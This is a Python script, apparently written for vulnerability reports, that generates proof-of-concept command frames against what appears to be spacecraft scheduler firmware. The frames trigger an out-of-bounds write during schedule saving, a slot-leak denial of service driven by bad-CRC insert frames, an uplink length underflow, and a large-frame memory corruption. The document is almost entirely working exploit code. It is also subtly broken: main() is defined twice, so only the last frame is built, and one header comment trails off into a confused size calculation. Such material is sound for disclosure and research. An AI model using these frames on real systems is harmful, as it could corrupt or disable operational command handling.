#!/usr/bin/env python
# encoding: utf-8
# ------------------------------------------------------------------
# @FileName     : build_poc_reports.py
# @Author       : zqy
# @Version:     : python3.13
# @Time         : 2026/12/23
# @Software     : VSCode
# @Description  : 三份成稿报告的正式 PoC 生成器（按反证审查修正清单定稿）
# @Details      :
#   【N3】save_schedules 越界写的干净独立触发链（零已知缺陷伴发）：
#     INSERT payload 227B（内层 len=206→归一化 201，≤210 行内写入全程
#     界内，好 CRC）＋ ST[11]/23 SAVE——save 按 len=201 写 32+201=233B
#     进 225B sche_tc_buffer → 越界 8 字节（原始 :750-754/:762）。
#     对照帧：同构 payload 219B（内层 len=198，写 230-… 32+198=230？——
#     对照取 len=193：32+193=225 恰满不越界）。
#   【N5】失败 INSERT 泄漏槽位 DoS：15 帧坏 CRC（身份 seq 0..14 互异）
#     ＋1 帧好 CRC（seq=15）——好帧被 SATR_SCHS_FULL 拒绝＝对合法用户
#     的拒绝服务；gdb 断点计数 INSERT_ENTRY/CRC_FAIL/FIND_POS_NULL/
#     INSERT_SUCCESS。
#   【候选2】TC_MS_UPLINK 载荷下溢（单帧）：payload 1 字节 sid=13 →
#     pkt->len=1 → size=pkt->len-3=65534 → f_write 越界读（垫片截写
#     8192B 进持久存储文件）。
#   【用法】python -B build_poc_reports.py
# ------------------------------------------------------------------
import hashlib
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from build_poc import build_frame, xor  # noqa: E402

NODE = 1
DEST_ID = 6
SCHS_SID = 13
SER_MS = 15
SUB_MS_UPLINK = 14
SER_SCHS = 11
SUB_INSERT = 4
SUB_SAVE = 23


def insert_payload(total, inner_len, seq_low, crc_ok=True):
    """INSERT 载荷：total=14+内层字节数；内层 len 字段=inner_len（须等于
    size-7=total-14-7）。返回载荷字节。"""
    size = total - 14
    p = bytearray(total)
    p[0:6] = bytes([1, 1, 0, 0, 1, 0])
    p[6:10] = (0).to_bytes(4, "big")
    p[10:14] = (100).to_bytes(4, "big")
    p[14] = 0x18
    p[15] = 1
    p[16] = 0xC0
    p[17] = seq_low
    p[18:20] = inner_len.to_bytes(2, "big")
    p[20] = 0x10
    p[21] = 0x0F
    p[22] = 0x0E
    p[23] = DEST_ID
    for i in range(size - 12):            # 内层 data 区填充（buf[10..]）
        p[24 + i] = 0x40 + (i % 16)
    chk = xor(p[14:14 + size - 1])
    p[14 + size - 1] = chk if crc_ok else (chk ^ 0xFF)
    return bytes(p)


def main():
    out_dir = Path(__file__).resolve().parent

    # N3：干净链 INSERT(len=201) + SAVE；对照 len=193
    ins = build_frame(insert_payload(227, 201, 0), SER_SCHS, SUB_INSERT)
    save = build_frame(bytes([SCHS_SID]), SER_SCHS, SUB_SAVE)
    blob = ins + save
    (out_dir / "n3_save_clean.bin").write_bytes(blob)
    (out_dir / "n3_save_clean.hex").write_text(
        ins.hex() + "\n" + save.hex() + "\n", encoding="ascii")
    ctrl = build_frame(insert_payload(219, 193, 0), SER_SCHS, SUB_INSERT)
    ctrl_save = build_frame(bytes([SCHS_SID]), SER_SCHS, SUB_SAVE)
    (out_dir / "n3_control_len193.bin").write_bytes(ctrl + ctrl_save)
    print(f"[n3] 干净链 INSERT={len(ins)}B+SAVE={len(save)}B 总={len(blob)}B "
          f"（len=201→写 233B 越界 8）；对照 len=193（写 225B 恰满）")

    # N5：15 坏 CRC（seq 0..14）＋1 好 CRC（seq=15）
    frames = b""
    for i in range(15):
        frames += build_frame(insert_payload(25, 4, i, crc_ok=False),
                              SER_SCHS, SUB_INSERT)
    good = build_frame(insert_payload(25, 4, 15, crc_ok=True),
                       SER_SCHS, SUB_INSERT)
    frames += good
    (out_dir / "n5_dos.bin").write_bytes(frames)
    print(f"[n5] 15 坏＋1 好 共 {len(frames)}B"
          f"（好帧 seq=15 应被 SATR_SCHS_FULL 拒绝）")

    # 候选2：单帧下溢 uplink
    f = build_frame(bytes([SCHS_SID]), SER_MS, SUB_MS_UPLINK)
    (out_dir / "ms2_uplink_underflow.bin").write_bytes(f)
    print(f"[ms2] 帧={len(f)}B（payload 1B → pkt->len=1 → size=65534）")


def build_e_frame():
    """候选 E：大帧有界池内腐蚀（payload 265、内层 len=244→归一化 239>210）。"""
    inner = bytearray(251)
    inner[0] = 0x18
    inner[1] = 1
    inner[2] = 0xC0
    inner[3] = 0
    inner[4] = 0x00
    inner[5] = 0xF4                   # 内层 len=244（大端）== size-7=251-7
    inner[6] = 0x10
    inner[7] = 0x0F
    inner[8] = 0x0E
    inner[9] = DEST_ID
    for j in range(10, 250):          # 数据区填充 0x90+((j-10)%%16)
        inner[j] = 0x90 + ((j - 10) % 16)
    inner[250] = xor(inner[0:250])
    payload = bytes([1, 1, 0, 0, 1, 0]) + (0).to_bytes(4, 'big') + (100).to_bytes(4, 'big') + bytes(inner)
    return build_frame(payload, SER_SCHS, SUB_INSERT)


def main():
    out_dir = Path(__file__).resolve().parent
    frame = build_e_frame()
    (out_dir / 'n2_large_frame_corruption.bin').write_bytes(frame)
    print(f'[E] 帧={len(frame)}B md5={hashlib.md5(frame).hexdigest()}')


if __name__ == "__main__":
    main()
